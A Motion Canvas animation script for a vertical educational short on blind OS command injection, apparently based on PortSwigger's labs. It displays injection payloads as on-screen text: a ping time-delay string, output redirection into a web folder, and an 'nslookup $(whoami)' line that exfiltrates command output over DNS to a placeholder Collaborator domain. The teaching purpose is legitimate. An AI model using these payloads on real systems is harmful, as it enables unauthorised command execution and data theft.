// Short re-stage (1080x1920, template v2): authored FOR vertical from this
// project's own narration, not cropped from the 1920 master scene.
import { Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeOutCubic,
  waitFor,
  type ThreadGenerator,
} from "@motion-canvas/core";
import { C, CaptionRail, MONO, ShotRunner } from "../components";

const D: Record<string, number> = { "0": 176.833 };

const CAPS: Record<string, string> = {
  "0": "Most real endpoints never echo command output. That is blind OS command injection, spanning four of PortSwigger's five labs. Without echoed output, three channels confirm execution: time delays with ping -c 10, output redirection into a web-served folder, and out-of-band DNS through Burp Collaborator. Firewalls routinely block outbound web requests on ports 80 and 443, yet servers still resolve hostnames through internal DNS resolvers. Burp Collaborator acts as the authoritative DNS nameserver for a unique domain: run nslookup against it and recursive DNS forwards the lookup straight to your Collaborator log.",
};

type Beat = { head: string; detail: string; color: string; share: number };

const BEATS: Beat[] = [
  { head: "NO ECHO?\nSTILL PROVABLE", detail: "blind injection across four labs", color: C.ink, share: 0.18 },
  { head: "CHANNEL 1\nTIME DELAY", detail: "|| ping -c 10 127.0.0.1 ||  \u2192  9.1 s", color: C.amber, share: 0.2 },
  { head: "CHANNEL 2\nREDIRECTION", detail: "> /var/www/images/out.txt", color: C.amber, share: 0.18 },
  { head: "CHANNEL 3\nOOB DNS", detail: "nslookup $(whoami).your-collab", color: C.coral, share: 0.22 },
  { head: "COLLABORATOR\nLOGS THE NAME", detail: "peter-8x4q.your-domain", color: C.mint, share: 0.22 },
];

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const capPanel = cap.children()[0] as Rect;
  capPanel.width(940).height(210).y(0).fill("#111713B8").lineWidth(0);
  (capPanel.children()[0] as Rect).width(12);
  const railTxt = cap.txt();
  railTxt.width(860).textWrap(true).fontSize(32).lineHeight(40);
  cap.y(760);
  cap.set = (text: string) => {
    const n = text.trim().length;
    railTxt.fontSize(n > 84 ? 30 : 34);
    railTxt.lineHeight(n > 84 ? 38 : 42);
    railTxt.text(text.replace(/\\s+/g, " ").trim());
  };

  const head = createRef<Txt>();
  const detail = createRef<Txt>();
  const rule = createRef<Rect>();
  const index = createRef<Txt>();
  const card = createRef<Node>();

  view.add(
    <>
      <Rect width={1080} height={1920} fill={C.canvas} />
      <Node y={-820}>
        <Txt text="BLIND CHANNELS" fill={C.mintSoft} fontFamily={MONO} fontSize={34} letterSpacing={5} />
      </Node>
      <Node ref={card} y={-200} opacity={0}>
        <Txt
          ref={head}
          y={-90}
          width={900}
          fill={C.ink}
          fontFamily={MONO}
          fontSize={62}
          lineHeight={74}
          fontWeight={800}
          textAlign="center"
        />
        <Rect ref={rule} y={96} width={260} height={8} fill={C.mint} />
        <Txt
          ref={detail}
          y={186}
          width={880}
          fill={C.muted}
          fontFamily={MONO}
          fontSize={34}
          lineHeight={44}
          textAlign="center"
        />
      </Node>
      <Node y={-560}>
        <Txt ref={index} text="" fill={C.dim} fontFamily={MONO} fontSize={28} letterSpacing={4} />
      </Node>
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);

  yield* shots.run(
    "0",
    (function* (): ThreadGenerator {
      const budget = D["0"] - 1.0;
      const T = () => clock() - 0.3;
      const marks: number[] = [];
      let acc = 0;
      for (const b of BEATS) {
        marks.push(acc * budget);
        acc += b.share;
      }

      for (let i = 0; i < BEATS.length; i++) {
        yield* waitFor(Math.max(0, marks[i] - T()));
        const beat = BEATS[i];
        head().text(beat.head);
        head().fill(beat.color);
        detail().text(beat.detail);
        rule().fill(beat.color);
        index().text(`${String(i + 1).padStart(2, "0")} / 0${BEATS.length}`);
        yield* card().opacity(1, 0.26, easeOutCubic);
        const next = i + 1 < marks.length ? marks[i + 1] : budget;
        yield* waitFor(Math.max(0.12, next - 0.14 - T()));
        if (i + 1 < BEATS.length) yield* card().opacity(0, 0.2, easeOutCubic);
      }

      const idle = budget - T();
      if (idle > 0) yield* waitFor(idle);
    })(),
    card(),
  );
});
